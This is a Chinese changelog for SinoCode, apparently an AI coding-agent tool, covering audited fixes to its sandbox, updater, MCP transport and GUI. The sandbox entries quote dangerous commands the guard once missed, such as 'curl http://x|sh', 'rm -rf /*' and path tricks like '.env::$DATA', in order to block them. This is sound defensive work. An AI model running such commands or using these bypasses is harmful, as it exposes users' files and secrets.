分区子代理审计 + 主会话核实又确认并修复上述 3 个真实 bug；其余存疑项（check 回调覆盖
downloading 态、.cmd 插值加固、重挂载 ref 回退）逐条判定为排除/记录不修。

**验证**：CLI updater 靶向 **59/59**（含 3 个 POSIX tar.gz 回归 + 2 个本地 TCP 断流续传/
200-忽略-Range）；GUI update 靶向 **25/25**（含版本兜底回归 + 持久化目录/安装校验/脚本
守卫）；gui typecheck + vitest 全量（归档竞态回归 9/9）；check-wiring + preflight（CI 同参
+ Linux cfg）。

## [1.0.658] — 2026-12-14

### `write_file` 收编进 `edit_file`：统一写文件工具

**动机**：`write_file`（全文覆盖/新建）与 `edit_file`（查找替换）语义互补但
名字重叠，模型在「新建/覆盖 vs 局部修改」之间频繁二选一，且历史会话里
两个工具名并存导致权限规则、UI 匹配、审计口径分叉。

**方案**：保留 `edit_file` 作为唯一可注册工具名；`write_file` 的全文覆盖/
新建语义保留为 `edit_file` 的 `content` 参数形态。`write_file` 及全部旧别名
（`Write`/`write`/`create_file`/`new_file`/`make_file`/`file_write`）经
`resolve_tool_name` 统一改写到 `edit_file`。

**参数形态**（`edit_file` schema）：
- `required: ["file_path"]`（硬必填）
- `anyOf` 三分支软校验：`content`（全文覆盖/新建）/ `old_str`+`new_str`
  （单编辑）/ `edits[]`（批量编辑）；`anyOf` 在部分 provider 网关支持不稳
  时退化为「只强制 file_path」，执行器教学报错兜底，不引入新的失败路径
- `content` 与 `old_str`/`new_str`/`edits[]` 互斥：同时传即报错，不静默取其一

**执行器分流**（`write_edit.rs::execute_edit_file`）：
- 有 `content` → 全文覆盖/新建路径（自动 `create_dir_all`、编码探测、
  BOM 保真、diff 生成）
- 有 `old_str`/`new_str` 或 `edits[]` → 查找替换路径（五层匹配、原子写盘、
  patch metadata）

**兼容层**：
- 历史会话 JSONL 事件保留原始工具名（`write_file`/`edit_file`）作为记录，
  回放/展示时经 `resolve_tool_name` 归一为 `edit_file`
- `permissions.json` 读取时一次性归一化 `write_file` 条目 → `edit_file`，
  已有 `deny: ["write_file"]` 配置自动等价于 `deny: ["edit_file"]`
- 插件 matcher / Claude Code 别名全部归一到 `edit_file`

**撤销/重做**（`impl_mcp_undo.rs`）：
- `UndoAction` 保留两个变体（`WriteFile` 字节快照 / `EditFile` 反向替换）
- `capture_undo_action` 按参数形态分流：有 `content` → `WriteFile`，
  有 `old_str`/`new_str` → `EditFile`

**权限/审计**（`failure_guard.rs` / `hooks_sandbox.rs` / `agent_mode.rs`）：
- 工具名匹配全部改为 `edit_file`
- `FileActivityKind` 的 Write/Edit 区分改由参数形态决定（有 `content` →
  Write，有 `old_str`/`edits` → Edit）
- AgentMode 白名单 `write_file` + `edit_file` 两条 → `edit_file` 一条

**UI/CLI**：
- 工具卡片动词统一为 `Update`（原 `write_file` 用 `Write`、`edit_file` 用
  `Update`，合并后不再区分）
- `turn_metrics` / `diff_preview` / `render_card` 工具名匹配改 `edit_file`
- GUI `EDITOR_TOOLS` / `FILE_OP_TOOLS` 集合去重

**回归**：
- 全量 `cargo test --workspace` 通过（含 847 条 `sinocode-tools` 单测、
  2744 条 `sinocode-core` 单测）
- `cargo clippy --workspace --all-targets --exclude sinocode-gui -- -D
  warnings` 零告警
- `cargo test -p sinocode-tools --test mcp_conformance` 通过
- `pwsh ./scripts/check-wiring.ps1` 通过（177 条接线契约全部满足）
- GUI `npm run typecheck` + `npm run test` 847/847 通过

### `run_single.rs` 跨尝试 usage 累加（P2 计费口径）

mid-stream 重试的每次尝试都被 API 真实计费，旧实现只保留最后一次尝试的
`usage`，重试轮用量全部漏记（少计费）。改为跨尝试累加 `prompt_tokens` /
`completion_tokens` / `cache_read_input_tokens` / `cache_creation_input_tokens`，
`last_inference_usage` 仍只留最后一次供锚点用。

### 第三轮审计：9 项确认缺陷落地（详见 docs/bug-audit-2026-12-14-r3.md）

**推理正确性**
- **中途重试拼接半截工具参数（Provider-1，高）**：`run_single.rs::infer_stream`
  流式中断重试时把上一次尝试的 `tool_call.arguments` 与新尝试的完整 JSON 直接
  `push_str` 拼接（重试请求不携带 tool_call，模型从头重发完整调用），产出
  `{"path":` + `{"path":"a.txt"}` 这类损坏参数并直接执行；现于重试前整体丢弃
  未完成工具调用。
- **MCP 取消不通知 + 注册表泄漏（MCP-1，高）**：执行器外层 `biased select!` 首位
  监听取消会 drop 调用的 future，内层 `notifications/cancelled` 与
  `pending_requests`/`router` 清理永不执行；改为只 race 超时、取消交内层处理，
  `stop()` 兜底清 pending 并 `mark_closed`。

**安全（沙箱 / 白名单）**
- **白名单 `..` 越界（F1，高）**：`normalize_allow_path` 只做分隔符/大小写归一，
  `D:/proj/../secret/.env` 以字符串前缀命中 `D:/proj/**` 被放行；改为词法消解
  `.`/`..` 后比较。
- **Windows 受保护路径变体绕过（F2/F3，中）**：`path_matches_protected` 策略 3 用
  `Path::ends_with`（Windows 区分大小写），`.GIT/CONFIG` 绕过 `.git/config`；尾点/
  尾空格/`::$DATA` 变体（`.env.` / `.env ` / `.env::$DATA`）绕过 `.env`。改为逐组件
  规范化比较（小写 + 去尾点空格 + 剥 ADS 默认流）。
- **`rm -rf /*` 未判灾难（F4，中）**：根判定只认字面 `/`，`/*`、`/.`、`/..` 漏判；
  扩为四种等价写法。

**MCP HTTP 传输**
- **响应 id 不校验（MCP-2，中）**：JSON 路径直接取 `result`（SSE 路径已按
  `expected_id` 过滤）；补 `validate_jsonrpc_response_id`。
- **通知忽略 HTTP 状态（MCP-3，中）**：`send_notification` 丢弃响应，4xx 拒绝
  `notifications/initialized` 仍报握手成功；非 2xx 直接报错。
- **HTTP 超时低于执行器预算（S1，中）**：reqwest 总超时 60s < 执行器 MCP 预算
  120s，60–120s 慢工具必被传输层截断；客户端兜底 300s，`tools/call` 300s，控制面
  请求 60s，连接 10s。

**回归测试**：`mid_stream_retry_does_not_corrupt_tool_call_arguments`（core）、
`race_mcp_call_polls_inner_future_on_cancellation`（tools）、
`allowlist_normalization_resolves_parent_dir`（tools）、
`http_json_response_id_must_match` / `http_notification_non_success_status_is_error` /
`http_timeouts_are_layered`（tools）、
`protected_suffix_matches_multi_component_path` /
`windows_protected_path_variants_are_normalized` / `rm_rf_root_variants_are_catastrophic`
（sandbox）。

**验证**：tools 847 / sandbox 126 / core agent 725 全绿；`cargo fmt --all -- --check`
通过；`pwsh ./scripts/preflight.ps1` 全绿（宿主与 Linux cfg clippy、
`extension-wasm`、`cargo metadata --locked`、接线/文档/体积/工作流棘轮）；GUI
`npm run typecheck` + 840 vitest 全绿。

**定性未改动**：取消吞成 Ok、usage 只取末次、MCP 反向请求/S​SE 解析边界、代次求和
比较、router 冷却、沙箱包装词带选项等候选未逐行复核，见审计文档第二节。

### 第四轮审计：19 项确认缺陷落地（详见 docs/bug-audit-2026-12-14-r4.md）

**推理正确性（子代理单轮 `run_single.rs`）**
- **取消后仍执行半截 tool_calls（P1，高）**：取消 `break` 走「正常结束」路径，已累积
  的 `chunk_tool_calls` 被原样带回下游执行；重试路径明确清空而取消路径没有。现取消
  出口 `tool_calls.clear()`（保留 content），与主路径 R13-F6 同口径。
- **mid-stream 重试漏计前几次尝试 usage（P2，中）**：每次尝试都被 API 真实计费，旧
  实现只留末次 usage，重试段漏计（cost_cap/token_cap 预算同步低估）。现
  `accumulated_usage` 跨尝试累加 prompt/completion/cache_read/cache_creation，
  `InferResult.usage` 计费用累计、`last_usage_token_anchor` 仍取末次（全上下文锚点），
  计费与锚点分离。
- **零 chunk 流退出后「正在继续重试」提示泄漏 30s（P3，低）**：waiting_notice 只在首
  chunk 到达时 abort，流在首 chunk 前退出（空响应/即时错误）则 JoinHandle 不被
  abort。现流循环结束/出错退出路径统一 abort。

**MCP 传输**
- **服务器→客户端反向请求被当通知吞掉（M1，低）**：`id+method` 反向请求（如服务器
  `ping`）走通知分发 `_ => {}` 静默丢弃，永远等不到响应。现
  `handle_stdio_notification` 识别反向请求，`write_stdio_reverse_response` 经既有
  stdin 写通道回空 result（stdout 仍单 reader 独占）；接线契约
  `mcp-stdio-notification-handler` needle 同步改为函数调用名（6 参调用被 rustfmt
  折行后原 `(&value,` 串静默失效）。
- **SSE 多行 data 未按 EventSource 规范拼接（M2，低）**：`handle_sse_event` 按 \n 切
  开后逐行解析 data，多行 JSON 被拆碎静默丢弃返回 `Ok(Null)`；事件内纯 \r 行边界也
  未处理。现多行 data 以 \n 拼接整体解析（失败退回逐行），`sse_event_lines` 按
  \r/\r\n/\n 统一切行。

**安全（沙箱 / 更新器 / WASM）**
- **管道进 shell 检测漏「wrapper+选项」（F5，中高）**：`sudo -u root bash` 里 `-u`
  不是 wrapper → 右段首个非 wrapper token 是 `-u` → 误判非 shell，危险命令逃过二次
  确认。现 wrapper 后允许跳过其「选项[+值]」再取 shell 候选；`permission.rs`
  `is_wrapper`（含 `contains('=')`）与 `search_shell.rs` DANGER_RE 两处同改
  （DANGER_RE 用纯字符类：regex crate 无 look-around，前版 lookahead 使
  `Regex::new` 失败 → OnceLock 静默降级 None → 正则危险检测整体失效）。
- **GUI 更新器全程无 SHA256 校验（U1，高）**：`download_to_file` 只有大小校验，注释
  却声称「完整性由 SHA256 兜底」；下载的 setup.exe 经 `/S` 静默执行，截断/篡改包以
  用户权限运行。现下载后拉 `SHA256SUMS.txt` 按基名选行校验，失败不进安装。
- **GUI 下载文件名无穿越防护（U3，中）**：URL 末段直接 `dest_dir.join`，可含 `\`、
  `C:x.exe` 盘符相对路径。现与 CLI R13-UPDATE-002 相同拒绝规则（分隔符/`..`/盘符
  前缀）。
- **CLI 匿名兜底 SHA256 校验被静默跳过（U2，中高）**：sums 文本被丢弃只反推资产清
  单，而 `SHA256SUMS.txt` 不含自身行 → `find_sha256_asset` 恒 None →「跳过校验」，
  TUI/REPL 周期任务自动暂存未校验 zip。现 `ReleaseInfo` 随行携带 sums 文本，
  staging 直接按行校验。
- **apply_pending 写新 exe 失败不回滚（U4，中）**：`rename(current→old_bak)` 成功后
  copy 失败只打日志，磁盘丢失 sinocode.exe。现 copy 失败分支 rename 回滚。
- **`--check-update` 两源均不可用误报已最新（U7，低）**：双源全失败仍 `Ok(None)` →
  打印「当前已是最新版本」。现区分「无更新」与「检查未完成」（后者 Err，与 GUI
  一致）。
- **WASM dispatch 5s 超时对宿主 await 不生效（U5，中）**：epoch deadline 只在 guest
  指令执行时检查，`add_to_linker_async` 注入真实 clocks/poll 后 guest 长计时器
  `poll.block` 可挂死宿主 await（一次 ToolResult 折叠被扩展无限挂起）。现
  instantiate_async + dispatch 双套 `tokio::time::timeout(5s)` 兜底，超时走
  outcome_for_trap。
- **WASM Store 内存无上限（U6，中）**：5s 预算内可 `memory.grow` 吃 GB 级宿主内存。
  现 `StoreLimitsBuilder` 256MiB + `store.limiter()`。

**GUI（src-tauri / 前端）**
- **忙时队列实际杀掉正在跑的推理（G1，中高）**：`QueueWhenBusy` 落到无条件
  `handle.abort()`；定时任务队列投递 → 前端 catch 再 invoke → 后端 try_lock 成功 →
  abort 正在跑的 Agent。现该分支也做 `agent_is_running` 判忙，运行中重新入队返回
  queued 而非 abort。
- **DiffViewer 异步响应无序号守卫（G2，中）**：旧响应覆盖新选择。现
  diffSeqRef/compareSeqRef 独立序号守卫，过期响应丢弃且不误清 loading。
- **compare_files git 出错误报「内容相同」（G3，中低）**：忽略 `output.status`。现
  `status.code()` 仅 0/1 合法（git diff --no-index 1=有差异），其余（含信号 None）
  Err 带 stderr。
- **mock-tauri health_check 形状错误（G4，低）**：返回 `true`，真实返回
  `HealthCheckResult{connected,error,..}`，e2e 状态显示断链。现返回真实形状。
- **lint_file 绕过路径沙箱 + 若干 Tokio 阻塞 I/O（G5，低）**：lint_file 无
  `validate_path_within_root`；changes/editor/dashboard/slash/config 多处同步阻塞
  I/O 上 async 执行器。现补路径校验、阻塞点包 `spawn_blocking`。
- **git_status porcelain rename/引号路径解析错误（G6，低）**：现
  `parse_porcelain_line`/`rename_new_path`/`unquote_git_path` 按 porcelain v1 解析
  rename 取新路径 + C 风格引号/八进制解码。

**回归测试**：`infer_stream_cancel_discards_tool_calls_keeps_content` /
`mid_stream_retry_sums_usage_for_billing_keeps_last_for_anchor` /
`run_single_bills_cross_attempt_sum_and_keeps_anchor_usage`（core）、
`stdio_reverse_request_gets_empty_result_response` /
`sse_multiline_data_joined_and_parsed` / `take_sse_event_handles_mixed_line_endings`
（tools）、sandbox permission 62 / executor lib 415、cli updater 53、GUI 170
（含 G6 porcelain 12 例、U1/U3 校验与文件名测试）、vitest 851、e2e 14。

**验证**：`cargo test --workspace` 全绿（core 2747 / tools 850，P1/P2/P3 与 M1/M2
回归测试均执行通过）；`cargo test -p sinocode-plugins --features extension-wasm`
全绿；靶向 sandbox permission 62 / executor lib 415 / mcp lib 101 /
mcp_conformance 1 / mcp_server_protocol 3 / cli updater 53 / GUI 170 全绿；
`pwsh ./scripts/preflight.ps1` 12 项全绿（宿主与 Linux cfg clippy、
extension-wasm、`cargo metadata --locked`、接线 177+发布链 4 契约、文档/体积/
工作流棘轮）；GUI `npm run typecheck` + vitest 851/1skip + e2e 14 全绿。

**定性未改动**：压缩路径 cancel、watchdog PID 复用、`session_stop` reason 措辞、
匿名兜底 zip-slip、校验-解包 TOCTOU、Windows 安装失败清 pending 等存疑/延期项
一律未改，见审计文档第三节。

## [1.0.656] — 2026-12-14

### 审查第二轮：存疑项全部复核定性，7 组确认缺陷落地（详见 docs/bug-audit-2026-12-14.md §五）

**正确性**
- **SSE 工具结果缺工具名（A5）**：`sinocode-server` `SseAdapter` 改存
  `(call_id, tool_name)` 队列，`ToolCallResult`/`ToolExecuted` 从 Started 反查工具名
  （照 CLI `engine_adapter` 口径，不改 core 事件契约），SDK 客户端可把结果关联到工具。
- **`dsh plugin --profile` 吞子命令（cli-D）**：`--profile` 仅消费「纯值」（非 `-`
  开头、非 `add`），`--profile add <src>` 不再把 add 当 profile 名而丢失安装意图。
- **GUI 同名并行工具丢卡/误标（GUI#10）**：`chatTransformers` started 去重由
  tool_name 改按 call_id（空 id 退回 name+running）；finished 配对除 type 外增校验
  call_id，splice 移位后 toolIdx 指向别卡不再误标。
- **GUI 队列定时器泄漏（GUI#11）**：`ChatPanel` 卸载 useEffect 清理 `flushTimerRef`
  轮询定时器，Agent 忙时卸载不再对已卸载组件 setState/误发消息。

**安全与健壮性（GUI 文件系统）**
- **遍历跟随符号链接（fs-3，DoS）**：`fs.rs` 4 处遍历（项目文件列表/文件搜索/内容
  搜索/符号搜索）改用不跟随链接的 `entry.file_type()`，符号链接环不再无限递归/栈
  溢出，指向根外的链接不再泄露外部文件。
- **内容搜索无大小上限（fs-4，DoS）**：`grep_content` 增 `GREP_MAX_FILE_BYTES=2MiB`
  上限，超大文件跳过，避免 OOM/卡死 spawn_blocking。
- **rename 移走符号链接目标（fs-5）**：新增 `validate_rename_source`（canonicalize
  父目录 + 保留最后一段 + symlink_metadata 判存在），rename 作用于链接本身而非目标。

**定性但未改动（零行为变更）**
- `openai.rs` 非流式无 STREAM_TIMEOUT：**设计如此**——非流式响应体由
  `BODY_READ_TIMEOUT_SECS` 包裹（openai.rs:523-525 注释与 :684/:1014/:1037 实现），
  无无限挂起面。
- `context/mod.rs` 压缩不响应 cancel_token：真缺陷但低危（有超时兜底，取消仅延迟
  非挂起）；最优解（run_loop 压缩 await 外包 select 监听取消）触及 agent 压缩路径，
  需独立全量回归，独立立项。

**回归测试**：新增 `tool_call_result_recovers_tool_name_from_started`（server）、
`profile_does_not_swallow_subcommand_or_option`（plugins）、
`walk_does_not_follow_dir_symlink_loop` / `grep_skips_oversized_files`（gui fs）、
`rename_source_tests` 4 条（gui util）、前端 vitest 2 条（同名并行各建一卡 /
finished 校验 call_id）。

**验证**：靶向 `cargo test` 全绿——plugins dsh 17 / server adapter_tests 11（含 A5
反查）/ gui rename_source+walk_and_grep 6（符号链接用例本机真实执行通过）；
`check-wiring.ps1` 177 条 0 失败、零引用 28=28；前端 `npm run typecheck` +
`npm run test`（836 通过 / 1 跳过）通过。

## [1.0.655] — 2026-12-14

### 审查修复：11 组确认缺陷落地，各配回归测试（详见 docs/bug-audit-2026-12-14.md）

**安全与一致性**
- **受限模式管道 RCE 漏拦（C1）**：`sinocode-sandbox` `has_pipe_to_shell` 由「按空白
  拆 token 找独立 `|`、shell 紧贴管道」改为**按 `|` 字节位置扫描**（排除 `||`），
  左段查下载词、右段跳过 `sudo/doas/env/nohup/command/exec/setsid/nice/time` 等
  包装词后要求首个真实词为 shell。此前 `curl http://x|sh`（无空格）、
  `curl u | sudo bash`（包装词）两类灾难命令整条漏拦。**全权模式整体放行属设计，
  本判定只在受限模式生效。**
- **tools 层同步（C1'）**：`sinocode-tools` `DANGER_RE` 的 `| (sh|bash)` 与
  `curl/wget | sh` 分支加可选包装词前缀组，与沙箱侧同口径。
- **server 沙箱装配口径分裂（A1）**：`sinocode-server` 启动与热重载补
  `approval_policy` 与 `allowed_paths`（项目根），对齐 CLI/GUI
  `build_sandbox_guard`。
- **GUI 写路径符号链接逃逸（fs-2）**：`validate_path_within_root` 新增
  `guard_write_target`，目标已存在时其真实路径也须在项目根内（此前只
  canonicalize 父目录，根内指向根外的链接可越界写）。
- **目录复制进自身/子目录无限递归（fs-1）**：`copy_entry` 复制目录前拒绝 `dest`
  位于 `src` 之内（前端只拦全等）。

**正确性与健壮性**
- **延迟工具注册/装载竞态（C3/C4）**：`ToolRegistry::register_deferred` /
  `take_deferred` 改为**单锁窗口**完成查重+插入 / 查重+摘除+登记，消除无锁窗口
  下的静默覆盖与分类索引重复登记。
- **server 原子写临时文件名固定（A7）**：`write_file` / `edit_file` 的临时名改为
  pid+纳秒+进程内序号，避免并发写同一文件共用 `.tmp` 互相覆盖/rename 失败。
- **GUI 运行态误判（GUI#5）**：`switch_session` / `delete_session` 改用
  `agent_handle.inner().is_finished()` 判定，自然完成后句柄残留不再长期误判为
  「运行中」。
- **CLI 缓存键漏维度（cli-A）**：`ChatCacheKey` 补 `local_commands` 摘要，`!!`
  结果变化会触发对话行重建，不再画旧输出。
- **CLI raw mode 不回滚（cli-B）**：`TerminalGuard::init` 的 `execute!` 失败时主动
  `disable_raw_mode()`，避免退出后终端留在 raw mode。
- **GUI 监听残留（GUI#9）**：StatusBar 斜杠命令监听在 await 后立即注销，卸载
  落在 await 期间时不再累积 Tauri 监听器。
- **GUI 压缩提示残留（GUI#3）**：`finalizeFinishedTurn` 入口兜底清除
  「正在压缩上下文...」临时行。

**回归测试**：新增 `pipe_to_shell_*`（3）、`register_deferred_*` / `take_deferred_*`
（2）、`unique_temp_path_*`（1）用例。

**验证**：`cargo clippy -p sinocode-{sandbox,tools,server,cli} --all-targets -D warnings`
通过；`check-wiring.ps1` 177 条 0 失败、零引用 28=28；前端 `npm run typecheck` +
`npm run test`（832 通过）通过。

**README 重写**：新增「Why SinoCode / 为什么选择 SinoCode」数据区块（本机实测
CLI 单二进制 30.5 MiB、GUI 44.6 MiB、Rust 源码约 41.1 万行、5,636 个 `#[test]`
+ 832 前端用例）。

## [1.0.654] — 2026-12-13

### 审查：近 3 次修复复核无功能问题；思考提示轮换缩短到 3.5 秒

**审查结论**（逐条复核 `4b83f91a` / `ca4bdac2` / `3314f5cc` 与工作树未提交修复，无行为变更）：
- 压缩进度提示：唯一生产发射点 `impl_step.rs::step_compact_with` 与 GUI 前缀
  `COMPACTION_PROGRESS_PREFIX`（「正在压缩上下文」）一致；清理覆盖摘要卡片、error、done
  与历史重放（重放不残留「进行中」）；两侧契约测试在位。
- 思考提示文案与 30 字上限：内置 100 条互不重复，新文案 26 字在上限内。
- `3314f5cc` 为 docs 变更（发布全量提交口径），无代码影响。
- StatusBar tooltip 朝上 + 右对齐：CSS 层叠顺序正确（base → pos=top → align=right，
  同特异性后者胜、属性互不冲突）；系统消息纯文本 pre-wrap：核实斜杠命令输出无 Markdown
  标记、📊 统计行分支在前；dsh 拒绝文案为纯文本补充。

### 变更：思考提示轮换周期 4.5s → 3.5s

- `THINKING_TIP_INTERVAL_MS` 4500 → 3500（`gui/src/services/thinkingTips.ts`）；Settings 的
  seconds 参数由常量派生自动跟随。
- 同步内置提示「思考提示每 3.5 秒换一条」、zh-CN/en 设置描述、ChatPanel / index.css 注释
  与轮换测试名称。Toast / 麦克风权限的 4500ms 与轮换无关，未动。

### 随本次发布入库（工作树修复，一并提交）

- StatusBar 连接状态悬停文案改「已连接到 <模型>」/「当前未连接大模型」，tooltip 朝上且
  右对齐，避免贴窗口底缘/右缘被裁切（`index.css` 新增 `[data-tooltip-align="right"]` 规则）。
- 聊天系统消息（/plugins、/mcp、/status 等斜杠命令输出）按纯文本 pre-wrap 渲染，逐字保留
  换行与缩进，不再被 Markdown 折叠成一行；📊 统计行保持斜体无边框。
- DSH cordis 运行时插件（TS bundle）拒绝文案补充架构不兼容说明；新增
  `docs/dsh-plugin-compat-assessment.md` 评估文档。

**验证**：`cargo test -p sinocode-core --lib test_step_compact_emits_visible_progress_notice`
1 通过；`cargo test -p sinocode-plugins dsh` 16 通过；`npm run typecheck` 通过、
`npm run test` 81 文件 / 832 用例通过（1 跳过）；发布质量门跑 `preflight.ps1 -SkipFormat`
（CI 对等 clippy + extension-wasm + Linux cfg + 契约门禁）、`cargo test --workspace --lib --bins`
与前端门禁。

## [1.0.653] — 2026-12-13

### 修复：代码审计确认的 10 个缺陷（更新双源 / 后台作业 / 脚本 API / 渠道与 hooks）

审计记录与逐条证据见 `docs/bug-audit-2026-12-13.md`。全部为经复核确认的 bug，
每项配能证明旧行为错误的回归测试；存疑/设计取舍项只记录、零行为变更。

**检查更新（GUI + CLI）**：
- Gitee API 与 `tags.atom` 兜底双失败时不再提前返回：记录失败后继续查 GitHub，
  仅两源皆空才报错（`update.rs::check_update`）。
- 预发布/占位 tag 不再占位：GUI `pick_latest_installable_release` 跳过不可解析 tag；
  CLI `check_for_updates` 新增 `include_prerelease`（默认 false），三处比较改用
  `is_newer_version`，`1.0.0-rc.5` 不再被误判为高于 `1.0.0`。
- 空 `GITHUB_TOKEN` 视同未设置，正确回退 `GITHUB_PAT`（CLI/GUI 双侧 `pick_github_token`）。

**渠道**：
- 「断开连接」改为单渠道：新增 `ConnectorManager::disconnect_channel`，
  `message_channel_disconnect(Option<String>)` 无参仍全断（向后兼容）。
- 渠道保存 `set_config` 失败不再静默吞错：补 toast 提示；webhook 三键 400ms 防抖。

**后台作业（sinocode-tools）**：
- `job_kill` 成功后句柄按「已结束」保留 60s，终止前输出仍可 `job_output` 读取；
  回收失败/5s 超时改为返回 `Err`，不再谎报「已终止」。
- 脚本 API `tools.result(-1)` / `tools.result_json(-1)` 不再被 `max(0)` 静默钳到
  第 0 个结果，与正索引越界一致明确报错。

**GUI hooks**：
- `config-reloaded` 监听在 `await` 期间卸载时立即注销，不再永久泄漏。
- `session_stats` 的 `cache_read_input_tokens` 补进事件映射，后端权威缓存命中值可生效。

**验证**：tools `cargo check --all-targets` + clippy 零告警；CLI clippy 零告警；
`bridge_tests` 越界用例（含新负索引断言）、`test_kill_background_retains_handle_and_output`、
GUI update 16 条、channel_connectors 8 条全绿；`useAgent.test.tsx` 2 条、
`MessageChannelsSettingsSection.test.tsx` 8 条通过；`npm run typecheck` 通过；
`check-wiring.ps1` 177 条 0 失败（零引用 28 项，基线 28）。

## [1.0.652] — 2026-12-12

### 新增 DSH 插件命令兼容层：终端 / 聊天输入框直接 `dsh plugin add` 安装

**需求**：在 SinoCode 的 TUI/REPL 终端或 GUI 聊天输入框直接输入 DSH 原生命令安装
插件/技能，无需改用 `/plugin install`：
`dsh plugin --profile web add github:alchaincyf/huashu-design`、
`dsh plugin --profile web add ds-harness-remote`。

**共享层**（`crates/sinocode-plugins/src/dsh.rs`，CLI/GUI 共用）：
- `parse_dsh_command`：识别 `dsh plugin`（大小写不敏感、可带前导 `/`），解析
  `--profile <name>` 与 `add <source>`；非 dsh 输入返回 `None`，绝不吞普通聊天。
- `normalize_dsh_source`：`github:owner/repo` 等 git 简写 → HTTPS URL；裸 npm 包名
  （含 @scope/版本/dist-tag）经 registry `repository` 字段定位源码仓库；本地路径须显式
  `./`/盘符（不用 `exists()` 判定，避免裸 npm 名碰巧同名目录被误吞）。
- `install_dsh_source`：git 源走既有 `install_from_git`（含根技能仓库取名修复）；npm 源
  经 registry.npmjs.org（失败回退 npmmirror）解析 repository，monorepo 子目录用
  `/tree/HEAD/<dir>` 定位；**DSH cordis 运行时插件（TS bundle）若仓库无可安装
  SKILL.md/插件包内容，明确报错拒绝安装，绝不幽灵安装**。
- `--profile` 是 DSH 概念，SinoCode 无对应实体：接受但忽略，安装到 user 作用域并附注。

**接线**（安装后必须热加载，装完即用，不能只落盘）：
- CLI：TUI `send_message` / REPL 行循环 / 空闲泵拦截 → `slash/dsh.rs::handle_dsh_command`
  → 安装 → `reload_plugin_runtime`（与 `/plugin install` 同一套 SessionStop→重建→
  SessionStart）；插话守卫把 dsh 命令与斜杠命令并列，绝不作为聊天文本注入运行中任务。
- GUI：`chat.rs::send_message_impl` 在 `SlashCommand::parse` 之前拦截 → 安装 →
  `reload_plugin_runtime` + `refresh-plugins` 事件；前端 `utils/dshCommand.ts` 的
  `isLocalCommand` 统一守卫（插话 / 会话标题）。

**验证**：共享层单测 14/14 + 真实网络 e2e 2/2（`github:alchaincyf/huashu-design` 装为技能
并进入运行时元数据、正文可加载；`ds-harness-remote` 诚实拒绝、零落盘）；CLI dsh 靶向
14/14；GUI typecheck 零错误 + vitest 820 过；接线契约 `dsh-command-parse` /
`dsh-install-hot-reload`（minFiles=3）防接线被删。

**边界**：`ds-harness-remote` 是 DSH cordis 运行时插件（P2P 远程访问，TS bundle），
SinoCode 不运行 DSH TS 本体、其仓库也无技能内容，故无法安装为可用插件——命令会明确解释
并引导到 DSH 本体或含 SKILL.md 的技能仓库。这是诚实兼容，不是安装失败 bug。

### 终端标题跟随会话名（TUI/REPL）+ 接线契约同步

- `terminal_title.rs` 新增 `CliSurface` / `effective_terminal_title` / `sync_terminal_title`：
  有会话标题显示会话标题，否则回落 `SinoCode:TUI` / `SinoCode:REPL`；TUI/REPL 的发送、
  保存、改名、resume、新建会话各收口统一调用 `sync_terminal_title`（OSC 0 + Windows
  SetConsoleTitle 双通道，过滤控制字符防注入）。
- 接线契约 `task-title-terminal` 更新到 `sync_terminal_title(`（minFiles=4）；
  `task-title-shared` 更新到重构后口径（`derive_task_title` 现为 core 纯函数 + 单测消费，
  终端标题已改为跟随会话名）。

## [1.0.651] — 2026-12-12

### 检查更新改为 Gitee + GitHub 双源，取版本更高者

**根因**：GitHub 侧 release 长期停在草稿（见下条），CLI/GUI 又只查 Gitee，导致
GitHub Releases 上的 Linux/macOS 产物对用户完全不可见——macOS 用户在本项目里
根本拿不到可自动更新的发行版。

**行为**（`crates/sinocode-cli/src/updater.rs::check_for_updates`、
`gui/src-tauri/src/update.rs::check_update`）：
- 先查 Gitee（原逻辑不变，含匿名限流时的 `tags.atom` 兜底），再查
  `api.github.com/repos/chydroid/sinocode/releases`；两源 release JSON 同构，
  合并成同一个列表后交给**同一套**平台过滤与版本比较，不存在第二套解析路径。
- 两源都有更新时只下载安装**版本号更高**的那个；同版本保留 Gitee（Gitee 先入列，
  `compare_versions_simple` 对同版本不判更优），国内用户继续走快源。
- 任一源失败不影响另一源：GitHub 请求异常只降级为「仅 Gitee」，不会让更新检查整体报错。
- GitHub 源可选 token 提升限流额度：优先 `GITHUB_TOKEN`，回退本机约定的
  `GITHUB_PAT`（两处首轮实现只读 `GITHUB_TOKEN`，本机设的是 `GITHUB_PAT`，
  实测会静默走匿名 60 次/小时；已改为 `github_token()` 统一取值）。

**顺带修掉的两个真实缺陷**（均为双源接入后才暴露）：
1. `updater.rs` 的平台/架构匹配会把 Linux 关键词命中到 `sinocode-macos-arm64.tar.gz`，
   且 arm64 机器默认拿 amd64 包。新增 `mentions_other_arch` 与
   `matches_only_own_platform` 守卫，选择顺序为「平台+本架构 → 平台+任意架构 →
   无平台标记通用包」；补回归测试 `test_find_platform_asset_prefers_own_arch`。
2. `update.rs` 的 `is_cli_zip_for_os` 必要条件写死 `name.contains("CLI")`，而 GitHub CI
   产物名是 `sinocode-windows-amd64.exe.zip`（不带 CLI）——GitHub release 一旦胜出，
   GUI 的 CLI 下载入口会**静默为空**。已兼容两源命名并补
   `test_is_cli_zip_accepts_github_asset_names`。

### GitHub release：草稿清理 + CI 直接发布 + SHA256SUMS

- **真相**：v1.0.631..v1.0.650 的 12 个 release 全部停在草稿（`GET /releases/tags/vX.Y.Z`
  一律 404、`download_count` 全为 0、约 1 GB 资产白占）。这不是「Gitee 没同步到 GitHub」，
  而是 `.github/workflows/release.yml` 用了 `draft: true`。已改为 `draft: false` +
  `make_latest: true`，正文取 `CHANGELOG.md` 对应版本段，与 Gitee 同源。
- 已把 v1.0.650 转为正式发布，并删除 11 个历史草稿（v1.0.635..v1.0.649，全部 204）；
  git tag 未受影响。**注意**：删除对象是 GitHub 上从未对外可见的草稿，
  不是历史发布产物归档——AGENTS.md §3 关于「不以释放配额为由删除历史产物」的约束仍然有效。
- `release.yml` 新增「生成 SHA256SUMS.txt」步骤并纳入 `files`：此前 GitHub 只有 5 个资产、
  **没有校验和文件**，而双源逻辑下 GitHub 版本更高时会从 GitHub 下载，
  `expected_sha256_for` 找不到清单只能跳过校验（降级为告警）。补上后两源都能校验，
  资产数变为 6。
- 本版本即为新 workflow 的首个发布物：发布后应能查到
  `GET /repos/chydroid/sinocode/releases/tags/v1.0.651` 返回 200 且附件 6 个含 `SHA256SUMS.txt`。

### publish.ps1：GitHub 回读核对 + 共享工作树提交白名单

- **第 9 段回读核对（只读、非致命）**：Gitee 发布完成后查 GitHub
